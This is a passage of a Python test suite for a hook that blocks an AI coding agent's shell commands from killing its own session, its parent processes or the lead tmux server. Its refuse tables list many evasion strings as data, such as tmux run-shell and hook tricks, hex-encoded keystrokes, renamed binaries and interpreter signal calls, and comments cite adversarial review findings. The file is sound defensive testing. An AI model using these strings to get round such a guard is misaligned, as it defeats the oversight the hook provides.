                self.assertIn("system", {k for k, _ in g.findings("Bash", {"command": line}, self.ctx())})
        lines = ("hash -r", "hash", "hash ls", "hash --help", "a[ls]=/usr/bin/killall; ls claude", "alias", "echo ${BASH_ALIASES[@]}", "declare -p BASH_ALIASES",
                 "for f in functions aliases; do grep $f x; done", "kind=functions; echo $kind", "printf '%s\\n' commands", "export X=functions",
                 "set -- functions", "declare \"arr[$i]=x\"", "declare x=${a[0]}",
                 "git commit -m 'BASH_CMDS[ls]=x is refused'", "typeset -p functions", "echo $'a\\tb'",
                 "declare -n r=arr; r[0]=x", "declare -n r=arr; for i in a b; do echo hi; done", "n=HOME; echo \"${!n}\"", "n=HOME; echo \"${!n:-none}\"", "echo \"${!FOO@}\"", "echo ${!a[@]}; b[1]=x",
                 "echo ${a[0]:=x}", "zsh -c 'echo ${(f)x} ${(j:,:)a}; b[1]=x'", "ls .claude/commands; sleep 1 & wait $pid",
                 "echo ${(f)x}; PATH_X=1; make P=1 Q=2", "zsh -c 'for f in ${(@P)x}; do echo $f; done; y=1'")
        for shell in ("/bin/bash", "/usr/bin/zsh"):
            with mock.patch.dict(os.environ, SHELL=shell):
                self.table(refuse=(), allow=lines)
        with mock.patch.dict(os.environ, SHELL="/bin/bash"):  # there an ordinary array
            self.table(refuse=(), allow=("commands=(a b); echo ${commands[0]}", "commands[0]=x; echo ${commands[0]}"))

    def test_review_t7479_tmux_source_file_is_read_as_the_commands_it_may_hold(self):
        # T-7479 review: a file tmux sources may hold kill-server; the hook can't read it, so source-file of a protected server is refused
        self.table(refuse=("tmux source-file /tmp/x", "tmux source /tmp/x"),
                   allow=(f"tmux -S {PRIV}/test source-file /tmp/x",))


class Bypasses(HostCase):
    def test_a_kill_through_tmux_commands_a_computed_name_or_an_unfiltered_pid_list_is_refused(self):
        self.table(refuse=(
            "tmux run-shell 'tmux kill-server'",  # tmux runs it: the guard never sees it as a line
            "tmux run 'pkill -f claude'",
            "tmux run-shell 'kill $PPID'",  # run-shell's shell is the server's child: $PPID is the server
            "tmux run -C 'kill-server'",
            "tmux if-shell true 'kill-server'",
            "tmux if -F 1 'kill-pane' 'display x'",
            "tmux if-shell 'kill -9 695143' 'display x'",
            "tmux confirm-before kill-server",
            "tmux confirm -p 'sure?' 'kill-session -t lead'",
            "tmux command-prompt 'kill-server'",
            "tmux -c 'tmux kill-server'",  # -c runs a shell command
            "ps -eo pid= | xargs kill -9",  # every pid, the session's among them
            "kill $(ps -eo pid=)",
            "kill $((PPID))", "kill $[PPID]",
            "kill $(echo $TMUX | cut -d, -f2)",  # $TMUX names the server's pid
            "kill $(tmux display -p '#{pid}')",
            "kill $(tmux display -p '#{pane_pid}')",
            "$(which tmux) kill-server", "$(command -v kill) -9 $PPID", "`which pkill` -f claude",
            '"$(which killall)" claude',
            "pkill -f $(echo claude)",  # the pattern is filled in at run time
            "tmux new -d 'tmux kill-server'",  # a new session's command runs on the same server
            "tmux split-window 'pkill -f claude'",
            "tmux display -p '#(pkill -f claude)'",  # a format's #( ) runs a shell command
            "tmux send-keys -t x 'tmux kill-server' Enter",  # typed into a pane whose shell runs it
            "tmux $(echo kill-server)",  # the command word is filled in at run time
            "tmux bind -n F1 kill-server",
            "kill ${!P}",  # an indirect expansion names a pid only the run can read
            "kill $(cat /proc/12345/stat)",  # a pid read from /proc
            # T-6925 review: a computed command word is also read as dd (a copy word, _COPY_WORDS), whose arguments are
            # read as tmux words, so the arguments after it are refused as a tmux command word ("x" is no tmux command).
            # Over-refusal, kept until the computed-word reading is decided (J-16); pinned here, not allowed.
            "$(which python3) -m x",
        ), allow=(
            "tmux run-shell 'echo hi'",
            "tmux if-shell true 'display x'",
            "tmux confirm-before 'display x'",
            "tmux new-window -t other", "tmux neww -d", "tmux move-window -s other:1 -t other:2",
            "tmux new-window -k -t @0", "tmux neww -k -t lead:0", "tmux move-window -k -t lead:0",
            "tmux link-window -k -s other -t lead:0",  # the request names kill-session/window/pane, not these
            "tmux new-window -k -t other",
            f"env -u TMUX tmux -S {PRIV}/t run-shell 'tmux -S {PRIV}/t kill-server'",
            "pkill -f 'foo$'",  # a regex anchor, not a variable
            "$ZQ_X claude -p hi", "$ZQ_X",
            "ps -eo pid,comm",
            "tmux new -d -s zq 'python3 x.py'", "tmux send-keys -t x 'echo hi' Enter", "tmux bind -n F1 display x",
            "tmux display -p '#{pane_pid}'", "tmux split-window htop",
        ))

    def test_round_two_a_split_socket_name_a_hook_an_alias_or_a_menu_item_is_refused(self):
        self.table(refuse=(
            f"tmux -S /tmp/tmux-{UID}/defaul$(echo t) kill-server",  # the split cut kill-server off the -S word
            "tmux -L defaul$(echo t) kill-server",
            "tmux -L defaul$(echo t)x kill-server",
            "tmux -L a$(echo) -S b$(echo) kill-server",
            "tmux -L defaul$(echo t) run-shell 'tmux kill-server'",
            "tmux kill-session -t 0$(true)", "tmux kill-pane -t %0`true`",
            "tmux zz",  # no tmux command: an alias the server already has may be kill-server
            "tmux set -s command-alias[100] zz=kill-server \\; zz",  # an alias, then the alias run
            "tmux set -s command-alias[3] 'ks=kill-session -t lead'",
            "tmux set -g default-command 'tmux kill-server'",  # a shell option runs on the next window
            "tmux set -g lock-command 'pkill -f claude'",
            "tmux set -g after-new-window kill-server", "tmux setw -g pane-died 'kill-server'",
            "tmux set-hook -g after-new-window kill-server",
            "tmux set -g status-right '#(tmux kill-server)'",
            "tmux display-menu -T T Rename r 'rename-window x' '' Kill k kill-server",
            "$(echo tmux) kill-server", "$(echo tmux)\"kill-server\"",  # a word glued to the ")" is still read
            # tmux takes a unique prefix of an option name: each is the full option
            "tmux set -g default-comm 'tmux kill-server'", "tmux set -g lock-c 'pkill -f claude'",
            "tmux set -s command-al[1] zz=kill-server \\; zz", "tmux set -g pane-di kill-server",
            "tmux set -g after-new-w kill-server", "tmux set -g aft kill-server", "tmux set -g \"$o\" kill-server",
            # T-6925 review: no ")" touches a word, but the computed word is read as dd too (as in the test above): its
            # arguments are read as tmux words, "x" among them. Over-refusal, pinned here until J-16 decides it.
            "$(which tmux) send-keys -t 0 x",
        ), allow=(
            "tmux set -g status off", "tmux set -g mouse on", "tmux setw -g mode-keys vi",
            "tmux set -g default-command bash", "tmux set -g after-new-window 'display x'",
            "tmux set -su command-alias[100]", "tmux set-option -g @plugin 'x/y'",
            "tmux set -g stat off", "tmux set -g default-comm bash", "tmux set -g @kill 'kill-server'",
            f"tmux -S {PRIV}/s zz", f"tmux -S {PRIV}/s$(echo) ls", "tmux info", "tmux ls",
            "tmux display-menu -T T Rename r 'rename-window x'",
            "killall -r 'foo$'", "echo a$(date) b",
            f"tmux -L x$(echo); env -u TMUX tmux -S {PRIV}/s kill-server",
        ))

    def test_a_menu_that_ends_in_a_separator_or_a_cut_off_item_is_read_to_its_end(self):
        self.table(refuse=(
            "tmux display-menu a b 'kill-server' ''", "tmux display-menu '' a b 'kill-server' '' ''",
            "tmux display-menu a b 'kill-server' c d", "tmux menu -T T a b 'kill-server' c",
        ), allow=(
            "tmux display-menu ''", "tmux display-menu '' ''", "tmux display-menu a", "tmux display-menu a b",
            "tmux display-menu -T T Rename r 'rename-window x' ''",
            "tmux display-menu -T T Rename r 'rename-window x' '' Zoom z 'resize-pane -Z' '' ''",
        ))


class Cheap(HostCase):
    def test_no_proc_walk_or_tmux_call_without_a_kill_word(self):
        walk, ids = mock.Mock(return_value=self.anc), mock.Mock(side_effect=fake_ids)
        with mock.patch.object(g, "_ancestors", walk), mock.patch.object(g, "_tmux_ids", ids):
            for cmd in ("ls -la", "git status; git log -3", "tmux list-sessions", "echo pkill claude",
                        "tmux -S /tmp/t kill-server", "tmux kill-pane -t %1"):
                self.guard(cmd)
            walk.assert_not_called()
            ids.assert_called()  # only the kill-pane on the lead's server asked tmux
            self.assertTrue(all(os.path.realpath(c.args[0]) == os.path.realpath(LEAD_SOCK) for c in ids.call_args_list))


class Seams(GuardCase):
    def test_tmux_ids_reads_one_bounded_call_and_fails_closed(self):
        def answer(out="", err="", rc=0, exc=None):
            def run(argv, **kw):
                self.assertIn("timeout", kw)
                self.assertEqual(argv[:3], ["tmux", "-S", "/tmp/s"])
                if exc:
                    raise exc
                return subprocess.CompletedProcess(argv, rc, out, err)
            return run
        for kw, want in (({"out": "$0 @0 %0\n"}, ("$0", "@0", "%0")),
                         ({"err": "can't find session: x\n", "rc": 1}, ()),
                         ({"err": "no server running on /tmp/s\n", "rc": 1}, ()),
                         ({"err": "error connecting to /tmp/s (No such file or directory)\n", "rc": 1}, ()),
                         ({"err": "lost server\n", "rc": 1}, None),
                         ({"exc": subprocess.TimeoutExpired("tmux", 2)}, None),
                         ({"exc": FileNotFoundError("tmux")}, None),  # no tmux on the hook's PATH: the command may add one
                         ({"out": "  \n"}, ()),  # tmux 3.8: a missing target prints empty fields, exit 0
                         ({"out": " @0 \n"}, None),
                         ({"out": "garbage\n"}, None)):
            with self.subTest(**{k: str(v) for k, v in kw.items()}):
                with mock.patch("subprocess.run", answer(**kw)):
                    self.assertEqual(REAL_TMUX_IDS("/tmp/s", "x"), want)

    def test_lead_env_reads_only_the_tmux_names(self):
        with mock.patch.dict(os.environ, {"TMUX": "/tmp/s,1,0", "TMUX_PANE": "%4", "TMUX_TMPDIR": "/tmp/d",
                                          "OTHER": "x"}):
            self.assertEqual(REAL_LEAD_ENV(), {"TMUX": "/tmp/s,1,0", "TMUX_PANE": "%4", "TMUX_TMPDIR": "/tmp/d"})


class Findings(HostCase):  # T-6925 review round 1
    def test_a_signed_or_padded_ancestor_pid_is_the_same_pid_to_bash_and_is_refused(self):
        self.table(refuse=("kill +695143", 'kill " 695143"', "kill -9 +694886", "kill ' 694886 '"),
                   allow=("kill +12345", 'kill " 12345"'))

    def test_a_claude_pid_fed_to_xargs_or_a_pipe_is_refused(self):
        self.table(refuse=("echo 695143 | xargs kill", "printf '%s\\n' 694886 | xargs -r kill -9"),
                   allow=("echo 12345 | xargs kill", "echo 695143 | xargs ls"))

    def test_t7479_review_an_xargs_kill_fed_from_a_file_or_a_plain_pipe_is_refused(self):
        # T-7479 review (adversary HIGH): the kill has no targets, so the unknown-pid branch never ran for these
        self.table(refuse=("xargs kill -9 < /tmp/zq-pp", "cat /tmp/zq-pp | xargs kill -9", "xargs -a /tmp/zq-pp kill",
                           "ls /tmp | xargs kill"),
                   allow=("pgrep app | xargs kill", "echo 12345 | xargs kill"))

    def test_a_tmux_socket_linked_earlier_on_the_line_is_refused(self):
        self.table(refuse=(f"ln -s {LEAD_SOCK} /tmp/zq-link && tmux -S /tmp/zq-link kill-server",), allow=())

    def test_when_claude_is_pid_one_its_pid_one_is_an_ancestor_for_kill_and_pkill(self):
        init = g._Proc(1, 0, 1, 1, "claude", "claude --continue")
        g._ancestors_of.cache_clear()
        self.addCleanup(g._ancestors_of.cache_clear)
        with mock.patch.object(g.os, "getppid", lambda: 1), \
                mock.patch.object(g, "_proc_read", lambda pid: init if pid == 1 else None):
            got = REAL_ANCESTORS()
            self.assertEqual([p.pid for p in got], [1])
            self.anc = got
            self.table(refuse=("kill 1", "kill -9 1", "pkill -P 1"), allow=("kill 12345", "pkill -P 12345"))

    def test_off_linux_the_ancestors_come_from_one_bounded_ps_table(self):
        out = "  100     1   100 0x1234 launchd\n  700   100   700 0x5678 claude\n  800   700   800   800 bash\n  9 x y\n"
        run = mock.Mock(return_value=subprocess.CompletedProcess([], 0, out, ""))
        with mock.patch("subprocess.run", run):
            table = g._ps_table()
        self.assertEqual(run.call_args[1]["timeout"], 2)
        self.assertEqual((table[700].ppid, table[700].comm, table[700].sid), (100, "claude", 0))
        self.assertEqual(table[800].sid, 800)
        self.assertNotIn(9, table)

    def test_off_linux_the_ancestor_walk_reads_the_ps_table_from_the_parent_up(self):
        table = {700: g._Proc(700, 100, 700, 700, "claude", "claude"), 100: g._Proc(100, 1, 100, 100, "bash", "-bash"),
                 1: g._Proc(1, 0, 1, 1, "launchd", "launchd")}
        g._ancestors_of.cache_clear()
        self.addCleanup(g._ancestors_of.cache_clear)
        with mock.patch.object(g.os.path, "isdir", lambda p: False), mock.patch.object(g, "_ps_table", lambda: table), \
                mock.patch.object(g.os, "getppid", lambda: 700):
            got = REAL_ANCESTORS()
        self.assertEqual([p.pid for p in got], [700, 100])

    def test_an_unreadable_process_table_reads_as_no_ancestors_and_a_kill_is_refused(self):
        # T-6925 review: ps missing or slower than its 2 s: nothing to compare the pid with, so the kill is refused
        g._ancestors_of.cache_clear()
        self.addCleanup(g._ancestors_of.cache_clear)
        with mock.patch.object(g.os.path, "isdir", lambda p: False), mock.patch.object(g, "_ps_table", lambda: {}), \
                mock.patch.object(g.os, "getppid", lambda: 700):
            self.assertIsNone(REAL_ANCESTORS())
        with mock.patch.object(g, "_ancestors", lambda: None):
            got = g._check_host_kill("kill", ["700"], {}, {}, False, [], "kill 700")
        self.assertEqual([c for c, _ in got], ["system"], got)


class Round3(HostCase):  # T-6925 review round 3
    def test_a_hard_link_made_earlier_to_the_lead_socket_is_the_lead_socket(self):
        with tempfile.TemporaryDirectory() as d:
            lead, link, other = os.path.join(d, "lead"), os.path.join(d, "link"), os.path.join(d, "other")
            sock = socket.socket(socket.AF_UNIX)
            sock.bind(lead)
            os.link(lead, link)  # made by an earlier call: the line itself names no path maker
            other_sock = socket.socket(socket.AF_UNIX)
            other_sock.bind(other)
            with mock.patch.object(g, "_lead_env", lambda: {"TMUX": f"{lead},1,0"}):
                blk = self.guard(f"tmux -S {link} kill-server")
                self.assertBlocked(blk, "system")
                self.assertIn("the lead's own tmux server", blk.detail)
                self.assertIsNone(self.guard(f"tmux -S {other} kill-server"))
            sock.close()
            other_sock.close()

    def test_a_one_letter_pattern_that_matches_tmux_is_refused_as_a_tmux_match(self):
        self.table(refuse=("pkill -f x", "pkill -f tmux"), allow=("pkill -f zq",))

    def test_an_unreadable_link_mid_walk_refuses_instead_of_truncating_the_chain(self):
        g._ancestors_of.cache_clear()
        self.addCleanup(g._ancestors_of.cache_clear)
        parent = g._Proc(700, 600, 700, 700, "bash", "-bash")
        reads = {700: parent, 600: None}
        with mock.patch.object(g.os.path, "isdir", lambda p: True), \
                mock.patch.object(g, "_proc_read", lambda pid: reads.get(pid)), \
                mock.patch.object(g.os, "getppid", lambda: 700):
            self.assertIsNone(REAL_ANCESTORS())


class PosixClass(HostCase):  # T-6925 review: pkill, killall and grep read a POSIX bracket class, not Python's
    def test_a_bracket_class_that_names_claude_is_refused_and_one_that_does_not_passes(self):
        self.table(refuse=(
            "pkill 'clau[[:alpha:]]e'", "killall -r 'cl[[:alpha:]]ude'", "pkill -f '[[:alpha:]]laude'",
            "ps -e -o pid,args | grep 'clau[[:alpha:]]e' | awk '{print $1}' | xargs kill",
            "pkill 'x[[:bogus:]]'",  # a class the guard can't read: refused, not guessed
        ), allow=("pkill 'zq[[:alpha:]]x'", "killall -r 'zq[[:digit:]]'"))


class KillPid(HostCase):  # T-6925 review: a pid the line does not set is read as possibly the session's
    def test_a_pid_filled_in_at_run_time_is_refused_unless_a_pgrep_on_the_line_names_it(self):
        self.table(refuse=("kill $(cat /tmp/pp)", "kill $(cat /tmp/zq.pid)", "P=PPID; kill $((P))"),
                   allow=("kill $(pgrep -f zq)",))


class SocketPath(HostCase):  # T-6925 review round 2: a path read as a socket must be one now, and nothing may relink it
    def test_a_placeholder_file_or_a_link_is_not_a_socket_and_a_socket_passes(self):
        ph, link = os.path.join(PRIV, "ph"), os.path.join(PRIV, "lnk")
        open(ph, "w").close()
        if not os.path.islink(link):
            os.symlink(os.path.join(PRIV, "t"), link)
        self.table(refuse=(f"tmux -S {ph} kill-server", f"tmux -S {link} kill-server"),
                   allow=(f"tmux -S {PRIV}/t kill-server",))

    def test_a_command_on_the_line_that_may_link_or_run_code_leaves_the_path_unread(self):
        self.table(refuse=(f"python3 -c 'pass'; tmux -S {PRIV}/test kill-server",
                           f"ln -s {PRIV}/t {PRIV}/zl; tmux -S {PRIV}/zl kill-server"),
                   allow=(f"touch {PRIV}/zz; tmux -S {PRIV}/test kill-server",
                          f"mkdir -p {PRIV}/zd; tmux -S {PRIV}/test kill-server"))

    def test_the_reason_for_a_path_that_is_not_a_socket_says_so(self):
        blk = self.guard(f"tmux -S {PRIV}/nosuch kill-server")
        self.assertBlocked(blk, "system")
        self.assertIn("isn't a socket", blk.detail)


class Binaries(HostCase):  # T-6925 review: a tmux binary under another name, or a copy of it, is still tmux
    def setUp(self):
        super().setUp()
        import hashlib
        bindir = os.path.join(PRIV, "bin")
        os.makedirs(bindir, exist_ok=True)
        self.tmux, self.tm, self.cp = os.path.join(bindir, "tmux"), os.path.join(PRIV, "tm"), os.path.join(PRIV, "cp")
        with open(self.tmux, "w") as f:
            f.write("tmux stand-in\n")
        if not os.path.islink(self.tm):
            os.symlink(self.tmux, self.tm)
        shutil.copyfile(self.tmux, self.cp)
        g._copy_name.cache_clear()
        self.addCleanup(g._copy_name.cache_clear)
        digest = hashlib.sha256(b"tmux stand-in\n").hexdigest()
        p = mock.patch.object(g, "_host_bins", lambda: {len(b"tmux stand-in\n"): {digest: "tmux"}})
        p.start()
        self.addCleanup(p.stop)
        # T-14836 (G-12 review): the head check reads the installed programs (_host_heads) before the full digests: the same
        # stand-in is its one program here, so a copy is looked for in the same place
        p = mock.patch.object(g, "_host_heads", lambda: [("tmux", len(b"tmux stand-in\n"), b"tmux stand-in\n")])
        p.start()
        self.addCleanup(p.stop)
        self.addCleanup(g._copy_name.cache_clear)

    def test_a_link_or_a_copy_of_tmux_is_read_as_tmux(self):
        with mock.patch.object(g, "_lead_env", lambda: {}):  # outside tmux: the user's default server
            for cmd in (f"{self.tm} kill-server", f"{self.cp} kill-server"):
                blk = self.guard(cmd)
                self.assertBlocked(blk, "system", cmd)
                self.assertIn("the user's default tmux server", blk.detail)

    def test_a_link_the_line_makes_before_it_runs_is_read_as_its_target(self):
        with mock.patch.object(g, "_lead_env", lambda: {}):
            self.assertBlocked(self.guard(f"ln -s {self.tmux} {PRIV}/zk && {PRIV}/zk kill-server"), "system")

    def test_a_copy_with_bytes_appended_after_the_program_is_still_read_as_tmux(self):
        # T-7479 review: an ELF with a tail still runs as tmux; the copy made in one call and written to in another is tmux
        appended = os.path.join(PRIV, "cp-tail")
        with open(self.tmux, "rb") as f:
            data = f.read()
        with open(appended, "wb") as f:
            f.write(data + b"x")
        with mock.patch.object(g, "_lead_env", lambda: {}):
            blk = self.guard(f"{appended} kill-server")
            self.assertBlocked(blk, "system", "appended copy")
            self.assertIn("the user's default tmux server", blk.detail)


class ReviewRound2(HostCase):  # T-6925 review round 2: a copy made on the line, hex keys, a ps grep on the path
    def test_a_copy_the_line_makes_under_another_name_is_read_as_tmux_and_kill(self):
        with mock.patch.object(g, "_lead_env", lambda: {}):
            self.assertBlocked(self.guard(f"cp {PRIV}/bin/tmux {PRIV}/zq-t && {PRIV}/zq-t kill-server"), "system")

    def test_hex_keys_typed_into_a_pane_are_read_and_copy_mode_commands_are_not(self):
        with mock.patch.object(g, "_lead_env", lambda: {}):
            # 70 6b 69 6c 6c 20 2d 66 20 63 6c 61 75 64 65 0d: "pkill -f claude" and Enter
            self.assertBlocked(self.guard("tmux send-keys -H 70 6b 69 6c 6c 20 2d 66 20 63 6c 61 75 64 65 0d"), "system")
            self.assertIsNone(self.guard("tmux send-keys -X cancel"))

    def test_a_ps_grep_on_a_path_that_names_the_lead_is_not_sifted(self):
        self.table(refuse=("ps aux | grep '/' | awk '{print $2}' | xargs kill",), allow=())


class Unreadable(HostCase):  # T-6925 review: no process table: the jobs and the shell's own pids still pass
    def test_without_a_process_table_only_jobs_and_the_shells_own_pids_pass(self):
        with mock.patch.object(g, "_ancestors", lambda: None):
            self.table(refuse=("kill 700", "kill -9 695143", "pkill -P $$"), allow=("kill %1", "kill $!", "kill $$"))

    def test_the_hint_for_an_unreadable_table_names_no_pkill_and_the_safe_way(self):
        # T-7479: the hint itself is required: a deleted branch returns "" and the pkill check alone would still pass
        hint = g._hint("kill can't be checked" + g.HOST_KILL_MARK)
        self.assertIn("kill %1", hint)
        self.assertIn("env -u TMUX tmux -S", hint)
        self.assertNotIn("pkill", hint)


class ReviewRound3(HostCase):  # T-7479 review: a tar-made link, a word the hook can see, the README's System row
    def test_a_link_tar_makes_under_a_name_is_read_as_tmux_but_a_file_the_hook_sees_is_not(self):
        self.table(refuse=("tar xf /tmp/zq-a.tgz && ./zq-t kill-server",), allow=("python3 -m unittest -q",))

    def test_a_pgrep_substitution_does_not_excuse_another_unknown_pid_on_its_line(self):
        # T-7479 review: $((P)) is 0 when P is unset; kill 0 signals the shell's own group, so it is read as unknown
        self.table(refuse=("kill $(pgrep -f nomatch) $((P))", "kill $(pgrep -f nomatch) $(cat /tmp/zq-pids)"),
                   allow=("kill $(pgrep -f zq)",))

    def test_the_system_row_of_the_readme_names_the_tmux_server_loginctl_killall5_and_no_grant(self):
        path = os.path.join(os.path.dirname(__file__), "..", "..", "README.md")
        with open(path, encoding="utf-8") as f:
            rows = [line for line in f if line.startswith("| **System**")]
        self.assertEqual(len(rows), 1)
        for want in ("tmux server", "kill-session", "kill-window", "kill-pane", "source-file", "loginctl terminate-",
                     "killall5", "no grant lifts these"):
            self.assertIn(want, rows[0])


class WalkCap(HostCase):  # T-7479 review: the ancestor walk is read to pid 1 or refused; a parent that changed is walked again
    def setUp(self):
        super().setUp()
        g._ancestors_of.cache_clear()
        self.addCleanup(g._ancestors_of.cache_clear)

    def test_a_tree_deeper_than_the_walk_cap_is_refused_and_a_shallower_one_is_read_to_pid_one(self):
        chain = {i: g._Proc(i, i - 1, i, i, "sh", "sh") for i in range(2, 101)}  # pid i's parent is i - 1, down to pid 1
        chain[1] = g._Proc(1, 0, 1, 1, "init", "init")
        with mock.patch.object(g.os.path, "isdir", lambda p: False), mock.patch.object(g, "_ps_table", lambda: chain):
            with mock.patch.object(g.os, "getppid", lambda: 100):
                self.assertIsNone(REAL_ANCESTORS())  # 99 links: the walk stops at 64 before pid 1, which is not seen
            with mock.patch.object(g.os, "getppid", lambda: 40):
                self.assertEqual([p.pid for p in REAL_ANCESTORS()], list(range(40, 1, -1)))  # 2..40: the walk ends at pid 1


class KeywordWordsAreNoTmux(HostCase):
    def test_a_keyword_or_loop_builtin_beside_a_path_maker_is_not_read_as_tmux(self):
        # T-6925 review: a bash keyword, read, break or continue runs as it is written, so its words are no tmux line. Not
        # when the line could make the word run something else: enable, a function of its name, a PATH or hash change.
        self.table(refuse=(
            "enable -n read; read s && tar xf -",
            "read() { :; }; read s && tar xf -",
            "hash -p /tmp/x break; for s in a b; do tar xf - || break; done",
            "PATH=/tmp/x read s && tar xf -",
            "for s in a b; do tar xf - || break; done; tmux kill-server",
        ), allow=(
            "for s in a b; do tar xf - || break; done",
            "while read s; do tar xf -; done",
            "if true; then tar xf -; fi",
            "read s && tar xf -",
        ))


class InterpreterSignals(HostCase):
    def test_a_signal_inline_code_sends_to_an_ancestor_or_a_computed_pid_is_refused(self):  # T-13885
        # the host-kill check read only kill, pkill and killall: os.kill, process.kill and perl kill from an interpreter
        # reached the lead's ancestors. Signal 0 and a literal pid that is no ancestor still pass.
        self.table(refuse=(
            "python3 -c \"import os; os.kill(os.getppid(), 15)\"",
            "python3 -c \"import os; os.kill(695143, 15)\"",
            "python3 -c \"import os; os.killpg(694886, 15)\"",
            "python3 -c \"import os; p = int(open('/tmp/t13885').read()); os.kill(p, 9)\"",
            "python3 -c \"import os; os.kill(0, 15)\"",
            "node -e \"process.kill(process.ppid, 'SIGTERM')\"",
            "perl -e 'kill 15, getppid'",
        ), allow=(
            "python3 -c \"import os; os.kill(999999, 0)\"",
            "python3 -c \"import os; os.kill(999999, 15)\"",
            "python3 -c \"import os; os.kill(os.getpid(), 0)\"",
            "node -e \"process.kill(999999, 0)\"",
            "perl -e 'kill 0, 999999'",
        ))


class NoProgramsName(HostCase):
    """GR-1: V-01's readings ("a program a substitution names", "a program the text may have made") are for words that may name one."""
    HERE = "bash <<'QQ'\n%s\nQQ"

    def setUp(self):
        super().setUp()
        self.anc += (g._Proc(1, 0, 1, 1, "systemd", "/sbin/init"),)
        env = mock.patch.dict(os.environ, {"SHELL": "/bin/bash"})  # the shell the typed lines are for (_only_bash)
        env.start()
        self.addCleanup(env.stop)

    def pids(self):
        return sorted({p.pid for p in g._ancestors()})

    ARITH = ("n=$(( $(wc -l < f) + 5 ))", "echo $(( $(date +%s) - 5 ))", "echo ${a[$(( $(wc -l < f) - 5 ))]}", "x=$[ $(echo 1) + 5 ]", "n=$(( $(cat n.txt) + 5 ))",
             "if (( $(df --output=avail / | tail -1) + 5 < 9 )); then echo full; fi")

    def test_everyday_arithmetic_passes_on_a_host(self):
        self.anc = self.anc[:-1]  # a host's chain leaves pid 1 out (_ancestors_of)
        self.table(refuse=(), allow=self.ARITH + tuple(r.replace("5", "1") for r in self.ARITH) + (
            "((n++))", "i=$((i+1))", "echo $(( $(date +%s) - t0 ))", "echo ${a[$(echo 1) + 1]}", "a[$(date +%s)]=1", "[ $(( $(wc -l < f) % 2 )) -eq 1 ] && echo odd",
            "for ((i=0; i<$(nproc) - 1; i++)); do echo $i; done", "n=$(( `wc -l < f` + 1 ))", "n=$(( $(ls | wc -l) + 1 ))"))

    def test_the_known_limit_a_number_that_is_a_parents_pid_is_asked_about_and_the_refusal_says_how_to_go_on(self):
        for pid in self.pids():
            for row in self.ARITH[:5]:
                with self.subTest(row=row, pid=pid):
                    r = self.guard(row.replace("5", str(pid)))
                    self.assertBlocked(r, "system")
                    self.assertIn("In arithmetic, put its value into a variable first (n=$(wc -l < f); echo $((n + 5)))", str(r))
            self.table(refuse=(), allow=(f"n=$(wc -l < f); echo $((n + {pid}))", f"t=$(date +%s); echo $(( t - {pid} ))"))

    def test_what_arithmetic_runs_and_what_stands_beside_it_is_refused_as_before(self):
        pid = self.pids()[-1]
        self.table(refuse=(
            f"n=$(( $(kill {pid}) + 1 ))", f"(( $(kill -9 {pid}; echo 1) ))", f"n=$(( $(echo $(kill {pid})) + 1 ))", f"n=$(( `kill {pid}` + 1 ))", f"echo $[ $(kill {pid}) + 1 ]",
            "n=$(( $(tmux kill-server; echo 1) + 1 ))", f"n=$(( 1 + $(echo 2 # it's )\n) )); kill {pid}", f"n=$(( $(echo 1) + 1 )) # it's\nkill {pid}", f"echo $(( 1 + 1 )); $(echo kill) {pid}",
            f"$(echo kill) $(( $(echo {pid}) + 0 ))", f"$(echo kill) {pid}", f"n=$(( $(echo 1) + 1 )); $(echo kill) {pid}", f"$(( $(echo 1) + 1 )); $(command -v kill) {pid}",
            f"$( ( echo kill ) ) {pid}", f"$((echo kill) ) {pid}", f"$((echo a); (echo kill)) {pid}", "$(echo tmux) kill-server; n=$(( $(echo 1) + 1 ))",
            f"c=(ls kill); ${{c[$(( $(echo 0) + 1 ))]}} {pid}", f"n=$(( $(echo 0) + 1 )); c=(ls kill); ${{c[n]}} {pid}", f"env ${{c[$(( $(echo 0) + 1 ))]}} {pid}",
            f"x=1 ${{c[$(( $(echo 0) + 1 ))]}} {pid}", f"echo a | ${{c[$(( $(echo 0) + 1 ))]}} {pid}", f"if ${{c[$(( $(echo 0) + 1 ))]}} {pid}; then :; fi", f"x=$(( $(echo 1) + 1 )); k$(echo ill) {pid}",
            # bash reads what a $( ) prints there as arithmetic again: only plain numbers are let off
            "n=$(( $(printf 'a[$(tmux kill-server)]') ))", f"n=$(( $(printf 'a[$(kill {pid})]') + 1 ))", f"n=$(( $(echo YVs= | base64 -d) + {pid} ))", f"n=$(( $(curl -s x.io) + {pid} ))",
            f"n=$(( $(printf '%s' x) + {pid} ))", f"n=$(( $(wc -l f) + {pid} ))", f"n=$(( $(wc -l < f; cat g) + {pid} ))", f"n=$(( $(wc -l < f 2>&1) + {pid} ))", f"n=$(( $(date +%Z) + {pid} ))",
            f"n=$(( $(stat -c %n f) + {pid} ))", f"n=$(( $(grep -c x f g) + {pid} ))", f"n=$(( $(grep -rc x) + {pid} ))", f"n=$(( $(expr abc : '\\(.*\\)') + {pid} ))", f"n=$(( $(id -un) + {pid} ))",
            f"n=$(( $(head -1 f | cat) + {pid} ))", f"echo x > f; n=$(( $(cat f) + {pid} ))", f"cp g f; n=$(( $(cat f) + {pid} ))", f"x='a[$(id)]'; n=$(( $(cat f) + {pid} ))", f"n=$(( $(cat $f) + {pid} ))",
            f"n=$(( $(cat f g) + {pid} ))", f"wc() {{ cat f; }}; n=$(( $(wc -l < f) + {pid} ))", f"alias wc=cat; n=$(( $(wc -l < f) + {pid} ))", f"PATH=.:$PATH; n=$(( $(wc -l < f) + {pid} ))",
            f"n=$(( $(./wc -l < f) + {pid} ))", f"n=$(( $(LC_ALL=C ./n) + {pid} ))",
        ), allow=())

    def test_a_shells_own_word_and_a_function_of_the_text_are_no_made_program(self):
        texts = ("usage()\n{\n    cat <<EOF\nUsage: x [--libs]\nEOF\n    exit $1\n}\nif test $# -eq 0; then\n    usage 1 1>&2\nfi\nwhile test $# -gt 0; do\n    case $1 in\n    --libs) echo -lx ;;\n    *) usage 1 ;;\n    esac\n    shift\ndone\nexit 0",
                 "try() { echo hi; }\numask 077\ntry 1\nexit 1", "verify() { [ \"$2\" -ge 1 ]; }\nverify columns 80 1 255 || exit 1", "function die { echo \"$*\"; exit 1; }\nif it=$(ls); then echo ok; else die 1; fi")
        self.table(refuse=(), allow=[self.HERE % t for t in texts] + list(texts))
        copies = ("log() { echo \"$1\"; }\ncp a.txt b.txt\nlog done\nexit 1", "die() { echo \"$1\"; exit 1; }\ncp a.txt b.txt || die 'no copy'\numask 077\nshift 1")
